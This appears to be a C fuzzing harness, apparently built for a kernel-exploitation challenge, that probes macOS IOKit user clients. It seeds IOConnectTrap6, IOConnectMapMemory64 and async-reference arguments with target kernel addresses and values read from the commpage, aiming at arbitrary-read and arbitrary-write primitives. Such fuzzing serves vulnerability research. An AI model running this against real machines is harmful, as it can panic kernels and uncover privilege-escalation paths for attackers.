/*
 * ucsurf -- the three IOKit entry points that take caller-supplied 64-bit values BY DESIGN.
 *
 * WHY THESE THREE AND NOT MORE externalMethod SELECTORS: 1.38M externalMethod calls and
 * a static sweep both found no path where a caller 64-bit value reaches an address
 * computation.  The flag needs an access steered to a chosen non-canonical address, so the
 * surfaces worth driving are the ones that hand the kernel raw 64-bit caller values:
 *
 *   --trap   IOConnectTrap6(connect, index, p1..p6)   SIX fully-controlled 64-bit values passed
 *            straight into a kernel function via iokit_user_client_trap ->
 *            getTargetAndTrapForIndex -> trap->func(target, p1..p6).  No struct copy, no size
 *            check, no dispatch-layer validation at all.  This is the closest shape in IOKit to
 *            the flag criteria, and the trap index itself is unchecked in some drivers.
 *   --map    IOConnectMapMemory64(connect, memoryType, task, &addr, &size, options).  memoryType
 *            is a caller uint32 handed to clientMemoryForType(); a driver that uses it as an
 *            array index without a bound reads a descriptor pointer out of bounds and then maps
 *            whatever it found.
 *   --async  IOConnectCallAsyncMethod(..., wakePort, reference[], referenceCnt, ...).  The
 *            reference array is up to 8 caller-controlled 64-bit values that the kernel stores in
 *            args->asyncReference and hands back on completion; a driver that treats a slot as a
 *            pointer or callback dereferences a value we chose.
 *
 * Every 64-bit slot is seeded with ASB_TARGET_KERN_ADDRESS / ASB_TARGET_KERN_VALUE read from the
 * commpage AT RUNTIME (regenerated every boot -- never hardcode).  Per-slot injection can satisfy
 * the arbitrary-READ criterion; pair injection (address slot + value slot in the same call) is
 * what the arbitrary-WRITE criterion needs.
 *
 * Infrastructure is deliberately defensive: one log and one
 * O_SYNC breadcrumb per run in the PROJECT directory (so attribution survives the reboot a panic
 * causes), an O_EXLOCK lock so two runs cannot interleave, and a fork-per-entry watchdog so a
 * call that wedges the caller in an uninterruptible kernel wait costs one entry, not the run.
 *
 * usage: ucsurf [--trap] [--map] [--async] [--worklist F] [--only CLASS]
 *               [--max-index N] [--max-sel N] [--timeout S] [--max-hangs N] [--dry-run]
 */
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <stdint.h>
#include <time.h>
#include <errno.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/time.h>
#include <IOKit/IOKitLib.h>
#include <mach/mach.h>

#define COMMPAGE_BASE   0x0000000FFFFFC000ULL
#define OFF_KERN_VALUE  0x330
#define OFF_KERN_ADDR   0x338

#define BAD_ARG         0xe00002c2u
#define UNSUPPORTED     0xe00002c7u
#define NOT_PRIVILEGED  0xe00002c1u
#define NOT_PERMITTED   0xe00002e2u
#define NOT_FOUND       0xe00002f0u     /* no trap at this index */

static const char *DENY[] = {
    "AppleAPFS", "AppleNVMe", "KeyStore", "IOUSBMassStorage", "AppleSEP", "Flash",
    "AppleEffaceable", "NVRAM", "AppleCredentialManager", "AppleSSD", "IOAHCI",
    "AppleRAID", "CoreStorage", "AppleFDE", "IOStorage", "AppleMobileFileIntegrity",
    "AppleS8000AESAccelerator", "DCPAV",   /* excluded for stability */
    0
};
static int denied(const char *c)
{ for (int i = 0; DENY[i]; i++) if (strstr(c, DENY[i])) return 1; return 0; }

static uint64_t g_addr, g_value;
static FILE *g_log;
static int   g_crumb = -1, g_dry;
static long  g_calls, g_hangs;

static void read_targets(void)
{
    volatile uint64_t *cp = (volatile uint64_t *)(uintptr_t)COMMPAGE_BASE;
    g_value = cp[OFF_KERN_VALUE / 8];
    g_addr  = cp[OFF_KERN_ADDR  / 8];
}

static void crumb(const char *fmt, ...)
{
    if (g_crumb < 0) return;
    char b[640];
    va_list ap; va_start(ap, fmt);
    int n = vsnprintf(b, sizeof b, fmt, ap);
    va_end(ap);
    if (n > 0) { pwrite(g_crumb, b, (size_t)n, 0); ftruncate(g_crumb, n); }
}

/* ---------------------------------------------------------------- traps */
static void sweep_traps(io_connect_t conn, const char *cls, int type, int maxindex)
{
    /* p1..p6 are passed to the trap function in registers, unvalidated. */
    for (int idx = 0; idx < maxindex; idx++) {
        uintptr_t p[6] = {0,0,0,0,0,0};
        g_calls++;
        crumb("TRAP probe class=%s type=%d index=%d p=all-zero call=%ld\n",
              cls, type, idx, g_calls);
        kern_return_t kr = g_dry ? 0 :
            IOConnectTrap6(conn, idx, p[0],p[1],p[2],p[3],p[4],p[5]);
        fprintf(g_log, "TRAP %s type=%d index=%d probe -> 0x%08x\n", cls, type, idx, kr);
        fflush(g_log);
        if (kr == UNSUPPORTED || kr == BAD_ARG || kr == NOT_FOUND)
            continue;                   /* no trap at this index (NOT_FOUND is the usual one) */
        fprintf(g_log, "TRAPLIVE %s type=%d index=%d r=0x%08x\n", cls, type, idx, kr);
        fflush(g_log);

        /* per-slot: one argument is the target address, the rest benign -> arbitrary READ */
        for (int s = 0; s < 6; s++) {
            memset(p, 0, sizeof p);
            p[s] = (uintptr_t)g_addr;
            g_calls++;
            crumb("TRAP slot class=%s type=%d index=%d slot=p%d value=ASB_ADDR"
                  " 0x%016llx call=%ld\n", cls, type, idx, s+1,
                  (unsigned long long)g_addr, g_calls);
            kr = g_dry ? 0 : IOConnectTrap6(conn, idx, p[0],p[1],p[2],p[3],p[4],p[5]);
            fprintf(g_log, "TRAP %s type=%d index=%d slot=p%d ASB_ADDR -> 0x%08x\n",
                    cls, type, idx, s+1, kr);
            fflush(g_log);
        }
        /* pair: one argument the address, another the value -> arbitrary WRITE */
        for (int a = 0; a < 6; a++) for (int v = 0; v < 6; v++) {
            if (a == v) continue;
            memset(p, 0, sizeof p);
            p[a] = (uintptr_t)g_addr; p[v] = (uintptr_t)g_value;
            g_calls++;
            crumb("TRAP pair class=%s type=%d index=%d addr=p%d value=p%d call=%ld\n",
                  cls, type, idx, a+1, v+1, g_calls);
            kr = g_dry ? 0 : IOConnectTrap6(conn, idx, p[0],p[1],p[2],p[3],p[4],p[5]);
            fprintf(g_log, "TRAP %s type=%d index=%d pair addr=p%d val=p%d -> 0x%08x\n",
                    cls, type, idx, a+1, v+1, kr);
            fflush(g_log);
        }
    }
}

/* ------------------------------------------------------- clientMemoryForType */
static void sweep_map(io_connect_t conn, const char *cls, int type)
{
    static const uint32_t MT[] = {
        0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,24,31,32,63,64,
        100,127,128,255,256,1000,0x7fff,0x8000,0xffff,0x10000,0x7fffffff,
        0x80000000u,0xfffffffeu,0xffffffffu
    };
    static const IOOptionBits OPT[] = { kIOMapAnywhere, 0, kIOMapReadOnly|kIOMapAnywhere };
    for (unsigned i = 0; i < sizeof MT / sizeof MT[0]; i++) {
        for (unsigned o = 0; o < sizeof OPT / sizeof OPT[0]; o++) {
            mach_vm_address_t at = 0; mach_vm_size_t sz = 0;
            g_calls++;
            crumb("MAP class=%s type=%d memoryType=0x%x options=0x%x call=%ld\n",
                  cls, type, MT[i], (unsigned)OPT[o], g_calls);
            kern_return_t kr = g_dry ? 0 :
                IOConnectMapMemory64(conn, MT[i], mach_task_self(), &at, &sz, OPT[o]);
            if (kr == KERN_SUCCESS) {
                fprintf(g_log, "MAPOK %s type=%d memoryType=0x%x options=0x%x"
                               " -> addr=0x%llx size=0x%llx\n",
                        cls, type, MT[i], (unsigned)OPT[o],
                        (unsigned long long)at, (unsigned long long)sz);
                fflush(g_log);
                IOConnectUnmapMemory64(conn, MT[i], mach_task_self(), at);
            } else if (kr != UNSUPPORTED && kr != BAD_ARG) {
                fprintf(g_log, "MAP %s type=%d memoryType=0x%x options=0x%x -> 0x%08x\n",
                        cls, type, MT[i], (unsigned)OPT[o], kr);
                fflush(g_log);
            }
        }
    }
}

/* ------------------------------------------------------- async reference array */
static void sweep_async(io_connect_t conn, const char *cls, int type, int maxsel)
{
    mach_port_t wake = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake) != KERN_SUCCESS)
        return;
    struct shape { int sc; size_t st; int soc; size_t sos; };
    static const struct shape SH[] = {
        {1,0,0,0},{0,0,0,0},{2,0,0,0},{0,0,1,0},{1,0,1,0},{0,8,0,0},{1,8,0,0},{0,64,0,0}
    };
    for (int sel = 0; sel < maxsel; sel++) {
        for (unsigned g = 0; g < sizeof SH / sizeof SH[0]; g++) {
            uint64_t ref[8], sin[8] = {0}, sout[16]; uint32_t soc = SH[g].soc;
            uint8_t stin[4096] = {0}, stout[8192]; size_t sos = SH[g].sos;
            /* per-slot, then pair, over the reference array */
            for (int mode = 0; mode < 3; mode++) {
                int lim = (mode == 2) ? 1 : 8;
                for (int s = 0; s < lim; s++) {
                    memset(ref, 0, sizeof ref);
                    const char *what;
                    if (mode == 0)      { ref[s] = g_addr;  what = "ref_ASB_ADDR"; }
                    else if (mode == 1) { ref[s] = g_value; what = "ref_ASB_VALUE"; }
                    else { ref[0] = g_addr; ref[1] = g_value; what = "ref_pair"; }
                    soc = SH[g].soc; sos = SH[g].sos;
                    g_calls++;
                    crumb("ASYNC class=%s type=%d sel=%d shape=%u refslot=%d %s call=%ld\n",
                          cls, type, sel, g, s, what, g_calls);
                    kern_return_t kr = g_dry ? 0 : IOConnectCallAsyncMethod(
                        conn, (uint32_t)sel, wake, ref, 8,
                        SH[g].sc ? sin : NULL, (uint32_t)SH[g].sc,
                        SH[g].st ? stin : NULL, SH[g].st,
                        SH[g].soc ? sout : NULL, &soc,
                        SH[g].sos ? stout : NULL, &sos);
                    if (kr != BAD_ARG && kr != UNSUPPORTED) {
                        fprintf(g_log, "ASYNC %s type=%d sel=%d shape=%u refslot=%d %s -> 0x%08x\n",
                                cls, type, sel, g, s, what, kr);
                        fflush(g_log);
                    }
                    if (mode == 2) break;
                }
            }
        }
    }
    mach_port_mod_refs(mach_task_self(), wake, MACH_PORT_RIGHT_RECEIVE, -1);
}

int main(int argc, char **argv)
{
    const char *worklist = "fuzz/worklist.txt", *only = NULL;
    int do_trap = 0, do_map = 0, do_async = 0;
    int maxindex = 32, maxsel = 24, entry_timeout = 90;
    long max_hangs = 12;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--trap")) do_trap = 1;
        else if (!strcmp(argv[i], "--map")) do_map = 1;
        else if (!strcmp(argv[i], "--async")) do_async = 1;
        else if (!strcmp(argv[i], "--dry-run")) g_dry = 1;
        else if (!strcmp(argv[i], "--worklist") && i+1 < argc) worklist = argv[++i];
        else if (!strcmp(argv[i], "--only") && i+1 < argc) only = argv[++i];
        else if (!strcmp(argv[i], "--max-index") && i+1 < argc) maxindex = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--max-sel") && i+1 < argc) maxsel = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--timeout") && i+1 < argc) entry_timeout = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--max-hangs") && i+1 < argc) max_hangs = atol(argv[++i]);
    }
    if (!do_trap && !do_map && !do_async) { do_trap = do_map = do_async = 1; }

    read_targets();
    int lk = open("fuzz/surf.lock", O_WRONLY|O_CREAT|O_EXLOCK|O_NONBLOCK, 0644);
    if (lk < 0) { fprintf(stderr, "another ucsurf run holds fuzz/surf.lock\n"); return 1; }
    char lp[256], cp[256];
    long long st = (long long)time(NULL);
    snprintf(lp, sizeof lp, "fuzz/surf-%lld-calls.log", st);
    snprintf(cp, sizeof cp, "fuzz/surf-%lld-breadcrumb.txt", st);
    g_log = fopen(lp, "a"); if (!g_log) { perror(lp); return 1; }
    setvbuf(g_log, NULL, _IOLBF, 0);
    g_crumb = open(cp, O_WRONLY|O_CREAT|O_SYNC|O_TRUNC, 0644);
    if (g_crumb < 0) { perror(cp); return 1; }
    printf("log=%s breadcrumb=%s\n", lp, cp);
    printf("ASB_TARGET_KERN_ADDRESS=0x%016llx  ASB_TARGET_KERN_VALUE=0x%016llx\n",
           (unsigned long long)g_addr, (unsigned long long)g_value);
    fprintf(g_log, "### ucsurf start ASB_ADDR=0x%016llx ASB_VALUE=0x%016llx"
                   " trap=%d map=%d async=%d maxindex=%d maxsel=%d\n",
            (unsigned long long)g_addr, (unsigned long long)g_value,
            do_trap, do_map, do_async, maxindex, maxsel);

    FILE *wf = fopen(worklist, "r"); if (!wf) { perror(worklist); return 1; }
    char line[256];
    while (fgets(line, sizeof line, wf)) {
        char cls[128]; int type;
        if (line[0] == '#' || sscanf(line, "%127s %d", cls, &type) != 2) continue;
        if (only && strcmp(cls, only)) continue;
        if (denied(cls)) continue;

        fflush(g_log);
        pid_t kid = fork();
        if (kid == 0) {
            io_iterator_t it;
            if (IOServiceGetMatchingServices(kIOMainPortDefault,
                    IOServiceMatching(cls), &it) != KERN_SUCCESS) _exit(0);
            io_service_t sv; int inst = 0;
            while ((sv = IOIteratorNext(it)) && inst < 2) {
                io_connect_t conn = 0;
                if (IOServiceOpen(sv, mach_task_self(), (uint32_t)type, &conn)
                        == KERN_SUCCESS) {
                    printf("OPEN %-38s type=%d\n", cls, type);
                    if (do_trap)  sweep_traps(conn, cls, type, maxindex);
                    if (do_map)   sweep_map(conn, cls, type);
                    if (do_async) sweep_async(conn, cls, type, maxsel);
                    IOServiceClose(conn);
                }
                IOObjectRelease(sv); inst++;
            }
            IOObjectRelease(it);
            fflush(g_log); fflush(stdout);
            _exit(0);
        }
        if (kid < 0) { perror("fork"); continue; }
        struct timeval t0, now; gettimeofday(&t0, NULL);
        int reaped = 0;
        for (;;) {
            int s2; pid_t r = waitpid(kid, &s2, WNOHANG);
            if (r == kid) { reaped = 1; break; }
            if (r < 0 && errno != EINTR) break;
            gettimeofday(&now, NULL);
            if ((now.tv_sec - t0.tv_sec) >= entry_timeout) break;
            usleep(50000);
        }
        if (!reaped) {
            kill(kid, SIGKILL);
            g_hangs++;
            fprintf(g_log, "HANG class=%s type=%d after %ds -- abandoned\n",
                    cls, type, entry_timeout);
            fflush(g_log);
            printf("HANG %-38s type=%d (hang %ld)\n", cls, type, g_hangs);
            if (g_hangs >= max_hangs) { printf("stopping: --max-hangs\n"); break; }
        }
    }
    fclose(wf);
    fprintf(g_log, "### ucsurf done hangs=%ld\n", g_hangs);
    printf("done hangs=%ld (per-run log is the source of truth, not this counter)\n", g_hangs);
    return 0;
}
